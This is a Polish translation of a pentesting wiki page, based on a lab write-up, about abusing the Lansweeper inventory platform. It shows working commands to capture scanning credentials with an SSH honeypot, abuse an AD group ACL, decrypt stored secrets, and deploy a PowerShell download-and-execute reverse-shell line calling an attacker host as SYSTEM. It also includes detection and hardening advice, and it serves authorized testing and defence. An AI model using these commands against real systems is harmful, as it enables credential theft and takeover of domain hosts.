# <span class="translation-source-anchor" id="lansweeper-abuse-przechwytywanie-danych-uwierzytelniających-odszyfrowywanie-sekretów-i-deployment-rce"></span><span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Nadużywanie Lansweeper: pozyskiwanie danych uwierzytelniających, deszyfrowanie sekretów i zdalne wykonanie kodu przez wdrażanie

{{#include ../../banners/hacktricks-training.md}}

Lansweeper to platforma do wykrywania i inwentaryzacji zasobów IT, często wdrażana w systemie Windows i zintegrowana z Active Directory. Dane uwierzytelniające skonfigurowane w Lansweeper są używane przez jego silniki skanujące do uwierzytelniania się na zasobach za pośrednictwem protokołów takich jak SSH, SMB/WMI i WinRM. Błędna konfiguracja często umożliwia:

- Przechwycenie danych uwierzytelniających przez przekierowanie celu skanowania do hosta kontrolowanego przez atakującego (honeypota)
- Nadużycie uprawnień ACL w AD udostępnionych przez grupy powiązane z Lansweeper w celu uzyskania zdalnego dostępu
- Odszyfrowanie na hoście sekretów skonfigurowanych w Lansweeper (ciągów połączeń i zapisanych danych uwierzytelniających do skanowania)
- Wykonanie kodu na zarządzanych punktach końcowych za pomocą funkcji wdrażania (często z uprawnieniami SYSTEM)

Ta strona podsumowuje praktyczne działania i polecenia, których atakujący mogą użyć podczas testów, aby wykorzystać te zachowania.

## <span class="translation-source-anchor" id="1-przechwytywanie-danych-uwierzytelniających-używanych-do-skanowania-za-pomocą-honeypot-przykład-ssh"></span><span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) Pozyskiwanie danych uwierzytelniających do skanowania za pomocą honeypota (przykład SSH)

Pomysł: utwórz Cel skanowania wskazujący na Twój host i przypisz do niego istniejące Dane uwierzytelniające do skanowania. Gdy skanowanie zostanie uruchomione, Lansweeper spróbuje uwierzytelnić się przy użyciu tych danych, a honeypot je przechwyci.<sup>[[1]](#references)</sup>

Przegląd kroków (interfejs WWW):
- Skanowanie → Cele skanowania → Dodaj cel skanowania
  - Typ: Zakres adresów IP (lub Pojedynczy adres IP) = Twój adres IP VPN
  - Skonfiguruj port SSH na taki, do którego można uzyskać dostęp (np. 2022, jeśli port 22 jest zablokowany)
  - Wyłącz harmonogram i zaplanuj ręczne uruchomienie
- Skanowanie → Dane uwierzytelniające do skanowania → upewnij się, że istnieją dane uwierzytelniające Linux/SSH; przypisz je do nowego celu (w razie potrzeby włącz wszystkie)
- Kliknij „Skanuj teraz” przy celu
- Uruchom honeypota SSH i pobierz przechwyconą próbę użycia nazwy użytkownika/hasła

Przykład z użyciem sshesame:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

Zweryfikuj przechwycone dane uwierzytelniające w usługach DC:

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Notatki
- Inne protokoły nie są równoważne: nasłuchujący usługę SMB/WinRM zwykle uzyskuje odpowiedź na wyzwanie NTLM, a nie hasło jawnym tekstem. Możliwość złamania jej lub przeprowadzenia ataku relay zależy od uzgodnionych zabezpieczeń protokołu; zobacz [zatruwanie sieci i ataki relay](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md). Uwierzytelnianie SSH za pomocą hasła jest zazwyczaj najprostszym przypadkiem uzyskania hasła jawnym tekstem.
- Uwierzytelnianie SSH za pomocą klucza publicznego ujawnia serwerowi nazwę użytkownika i odcisk palca klucza publicznego, **ale nie** klucz prywatny ani jego hasło. Odzyskaj dane uwierzytelniające oparte na kluczach z przejętego serwera Lansweeper, zamiast oczekiwać, że honeypot je ujawni.<sup>[[2]](#references)</sup>
- Wiele skanerów identyfikuje się za pomocą charakterystycznych banerów klienta (np. RebexSSH) i będzie próbować wykonywać nieszkodliwe polecenia (uname, whoami itd.).

### <span class="translation-source-anchor" id="kolejność-wyboru-poświadczeń-ma-znaczenie"></span><span class="translation-source-anchor" id="credential-selection-order-matters"></span>Kolejność wyboru danych uwierzytelniających ma znaczenie

Podczas ponownego skanowania Lansweeper najpierw ponawia próbę z danymi uwierzytelniającymi, które ostatnio zadziałały dla danego zasobu, następnie używa jawnie przypisanych danych uwierzytelniających w skonfigurowanej kolejności, a na końcu globalnych danych uwierzytelniających tego samego typu. Honeypot, który akceptuje pierwsze uwierzytelnienie hasłem, zwykle nie zarejestruje późniejszych danych uwierzytelniających użytych w ramach mechanizmu awaryjnego; podczas autoryzowanej oceny ścieżki użycia danych uwierzytelniających rejestruj i odrzucaj próby, jeśli celem jest zweryfikowanie całej sekwencji awaryjnej.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-uzyskaj-zdalny-dostęp-dodając-siebie-do-grupy-app-admin"></span><span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) Nadużycie AD ACL: uzyskaj zdalny dostęp, dodając siebie do grupy administratorów aplikacji

Użyj BloodHound, aby wyliczyć efektywne uprawnienia przejętego konta. Częstym wynikiem jest grupa specyficzna dla skanera lub aplikacji (np. „Lansweeper Discovery”) posiadająca uprawnienie GenericAll do uprzywilejowanej grupy (np. „Lansweeper Admins”). Jeśli uprzywilejowana grupa należy również do grupy „Remote Management Users”, WinRM będzie dostępny, gdy dodamy do niej siebie.<sup>[[1]](#references)[[5]](#references)</sup>

Przykłady zbierania danych:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

Wykorzystanie GenericAll na grupie za pomocą BloodyAD (Linux):<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Następnie uzyskaj interaktywną powłokę:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

Wskazówka: Operacje Kerberos są wrażliwe na czas. Jeśli napotkasz KRB_AP_ERR_SKEW, najpierw zsynchronizuj czas z kontrolerem domeny (DC):

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-odszyfrowywanie-sekretów-skonfigurowanych-w-lansweeper"></span><span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) Odszyfruj sekrety skonfigurowane w Lansweeperze na hoście

Na serwerze Lansweeper witryna ASP.NET zazwyczaj przechowuje zaszyfrowany ciąg połączenia oraz klucz symetryczny używany przez aplikację. Mając odpowiedni dostęp lokalny, możesz odszyfrować ciąg połączenia z bazą danych, a następnie wyodrębnić zapisane poświadczenia skanowania.<sup>[[1]](#references)</sup>

Typowe lokalizacje:
- Konfiguracja witryny: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- Klucz aplikacji: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

Użyj SharpLansweeperDecrypt, aby zautomatyzować odszyfrowywanie i zrzucanie zapisanych poświadczeń. Bez argumentów bieżący plik wykonywalny odszyfrowuje `web.config`, łączy się z bazą danych i zrzuca wszystkie skonfigurowane poświadczenia skanowania; `-e` obsługuje również odszyfrowywanie offline/ręczne, gdy zaszyfrowana wartość i plik klucza są już dostępne:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

Oczekiwane dane wyjściowe obejmują szczegóły połączenia z bazą danych oraz dane uwierzytelniające do skanowania zapisane jawnym tekstem, takie jak konta Windows i Linux używane w całym środowisku. Konta te często mają podwyższone uprawnienia lokalne na hostach domenowych:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

Użyj odzyskanych poświadczeń do skanowania systemu Windows, aby uzyskać dostęp z podwyższonymi uprawnieniami:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Wdrożenie Lansweeper → RCE jako SYSTEM

Jako członek grupy „Lansweeper Admins” uzyskujesz w interfejsie webowym dostęp do sekcji Wdrożenie i Konfiguracja. W sekcji Wdrożenie → Pakiety wdrożeniowe możesz tworzyć pakiety uruchamiające dowolne polecenia na wybranych zasobach. Lansweeper używa administracyjnych poświadczeń skanowania, aby uzyskać dostęp do Harmonogramu zadań i `C$` na celu, a następnie tworzy zadanie na potrzeby wdrożenia. Gdy pakiet korzysta z trybu uruchamiania **Konto systemowe**, ładunek jest wykonywany jako `NT AUTHORITY\SYSTEM`; inne tryby uruchamiania mogą korzystać ze zmapowanych poświadczeń skanowania lub aktualnie zalogowanego użytkownika, dlatego sprawdź wybrany tryb, zamiast zakładać, że jest to SYSTEM.<sup>[[1]](#references)[[7]](#references)</sup>

Ogólne kroki:
- Utwórz nowy pakiet wdrożeniowy, który uruchamia jednolinijkowe polecenie PowerShell lub cmd (reverse shell, dodanie użytkownika itp.).
- Wskaż żądany zasób (np. DC/host, na którym działa Lansweeper) i kliknij Deploy/Run now.
- Przechwyć powłokę jako SYSTEM.

Przykładowe ładunki (PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

OPSEC
- Działania związane z wdrażaniem są głośne i pozostawiają ślady w dziennikach Lansweeper i dziennikach zdarzeń systemu Windows. Korzystaj z nich rozważnie.

### <span class="translation-source-anchor" id="artefakty-wdrożenia-i-drugi-punkt-ujawnienia-poświadczeń"></span><span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>Artefakty wdrażania i drugi punkt ujawnienia poświadczeń

Skaner zapisuje plik wykonywalny wdrożenia w lokalizacji `C:\Windows\LSDeployment` za pośrednictwem `C$`. Pliki pakietów są zwykle odczytywane z udziału `DefaultPackageShare$`, którego zapleczem jest `C:\Program Files (x86)\Lansweeper\PackageShare`, albo z udziału pakietów przypisanego do zakresu adresów IP. Co istotne, Lansweeper informuje, że poświadczenie udziału pakietów jest przechowywane w **postaci odwracalnie zaszyfrowanej w rejestrze każdego komputera otrzymującego wdrożenie**. Traktuj przejęty zarządzany punkt końcowy jako potencjalny punkt ujawnienia danych konta tego udziału. Podczas odtwarzania aktywności Lansweeper sprawdzaj katalog wdrożenia, historię zadań zaplanowanych oraz skonfigurowane udziały pakietów.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="wykrywanie-i-hardening"></span><span class="translation-source-anchor" id="detection-and-hardening"></span>Wykrywanie i wzmacnianie zabezpieczeń

- Ogranicz lub wyłącz anonimowe wyliczanie zasobów SMB. Monitoruj cykliczne sprawdzanie RID oraz nietypowy dostęp do udziałów Lansweeper.
- Kontrola ruchu wychodzącego: blokuj lub ściśle ograniczaj wychodzące połączenia SSH/SMB/WinRM z hostów skanera. Generuj alerty dotyczące niestandardowych portów (np. 2022) oraz nietypowych banerów klienta, takich jak Rebex.
- Chroń `Website\\web.config` i `Key\\Encryption.txt`. Przechowuj sekrety w zewnętrznym sejfie i zmieniaj je po ujawnieniu. Rozważ użycie kont usług z minimalnymi uprawnieniami oraz gMSA, jeśli jest to możliwe.
- Monitorowanie AD: generuj alerty dotyczące zmian w grupach powiązanych z Lansweeper (np. „Lansweeper Admins”, „Remote Management Users”) oraz zmian ACL przyznających uprawnienia GenericAll/Write do członkostwa w uprzywilejowanych grupach.
- Kontroluj tworzenie, zmiany i wykonywanie pakietów Deployment oraz koreluj nowe zdalne zadania zaplanowane z zapisami w lokalizacji `C:\Windows\LSDeployment`; generuj alerty, gdy pakiety uruchamiają `cmd.exe`/`powershell.exe` lub nawiązują nieoczekiwane połączenia wychodzące.
- Przyznawaj poświadczeniom udziału pakietów wyłącznie uprawnienia **Odczyt i wykonanie** i nigdy nie używaj ich ponownie do administrowania. Jeśli to możliwe, preferuj inwentaryzację opartą na agentach: gdy wszystkie komputery są skanowane przez agenta, a moduł wdrażania nie jest używany, Lansweeper nie wymaga przechowywania poświadczeń skanowania komputerów.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>Powiązane tematy
- [Wyliczanie SMB/LSA/SAMR i cykliczne sprawdzanie RID](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Uwierzytelnianie Kerberos i zagadnienia związane z rozbieżnością zegarów](kerberos-authentication.md)
- [Analiza ścieżek BloodHound](bloodhound.md)
- [Wykorzystanie WinRM i ruch boczny](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>Źródła
- [1] [HTB: Sweep — wykorzystywanie skanowania Lansweeper, ACL AD i sekretów do przejęcia kontrolera domeny (0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame (honeypot SSH)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [Tworzenie i mapowanie poświadczeń skanowania — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [Wymagania dotyczące wdrażania — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
